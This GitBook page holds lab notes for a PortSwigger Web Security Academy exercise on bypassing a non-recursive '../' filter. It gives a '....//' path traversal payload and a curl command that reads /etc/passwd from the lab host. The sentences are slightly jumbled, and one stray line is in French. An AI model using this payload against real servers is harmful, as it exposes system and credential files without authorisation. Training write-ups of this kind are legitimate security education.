---
description: >-
  File Path Traversal Traversal Sequences Removed without Recursive Processing notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# File Path Traversal Traversal Sequences Removed without Recursive Processing

### File Path Traversal, Traversal Sequences Stripped Non-recursively

{% embed url="https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively" %}

Un payload fonctionnel utilise donc des chaînes telles que :

Since the code removes `../` occurrences directly, it is possible to bypass this mechanism by **doubling the points and bars**. When the filtered sequence is removed, there is always a workable part of it.

The objective is to recover the contents of the **/etc/passwd** file.

The application removes the cross sequences (`../`) provided by the user, but does so **not recursively**.

```bash
....//....//....//....//etc/passwd
```

Example with **curl**:

{% code overflow="wrap" %}
```bash
curl 'https://0ae0005c04ab83ac82531f6d002300a2.web-security-academy.net/image?filename=....//....//....//....//....//etc/passwd'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (252).png" alt=""><figcaption></figcaption></figure>
